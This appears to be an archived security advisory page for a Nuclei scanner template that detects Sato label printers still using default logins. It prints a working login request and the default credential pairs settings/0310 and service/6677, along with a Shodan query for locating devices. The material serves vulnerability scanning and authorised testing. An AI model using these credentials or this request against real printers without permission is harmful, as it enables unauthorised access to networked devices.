---
title: 'sato-default-login: Sato - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: sato
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sato/sato-default-login.yaml
biupoc_url: https://poc.biu.life/ti/fIEUUZbv2o1pjGbfXIZ-h_x-_MtmYM9eaiuTSzFMTcqiK-9NfdnLgYwXgiHHXDhOnZv-wzP6ZX4
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sato/sato-default-login.yaml
- https://s4e.io/tools/sato-default-login-detection-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/sato/sato-default-login.yaml
- https://www.manual.sato-global.com/printer/clnxplus/main/main_GUID-34A89932-B9E1-4CC4-9774-D8276472842E.html
- https://forum.greenbone.net/t/sato-cln4x-label-printer-default-credentials-vt/5165
---

# sato-default-login: Sato - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fIEUUZbv2o1pjGbfXIZ-h_x-_MtmYM9eaiuTSzFMTcqiK-9NfdnLgYwXgiHHXDhOnZv-wzP6ZX4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sato
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sato using default credentials was discovered.

## PoC

```yaml
id: sato-default-login

info:
  name: Sato - Default Login
  author: y0no
  severity: high
  description: |
    Sato using default credentials was discovered.
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Sato"
  tags: sato,default-login,printer,intrusive,vuln

http:
  - raw:
      - |
        POST /WebConfig/lua/auth.lua HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}

        group={{username}}&pw={{password}}

    attack: pitchfork

    payloads:
      username:
        - 'settings'
        - 'service'
      password:
        - '0310'
        - '6677'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"r":0'
          - 'groups":["user'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d16b8c27a3635252b598d24d4b4fdf4d0169a95424f86715b4e5eaf8ee90b1ac0220717bdec3b29cfa93cb2fdb67d7ff4d30dfcbf3c0ff0dbd33ecd580803f63b276:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sato-default-login-sato-default-login.yaml`](../../pocs/2025/2025_sato-default-login-sato-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sato/sato-default-login.yaml
- https://s4e.io/tools/sato-default-login-detection-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/sato/sato-default-login.yaml
- https://www.manual.sato-global.com/printer/clnxplus/main/main_GUID-34A89932-B9E1-4CC4-9774-D8276472842E.html
- https://forum.greenbone.net/t/sato-cln4x-label-printer-default-credentials-vt/5165
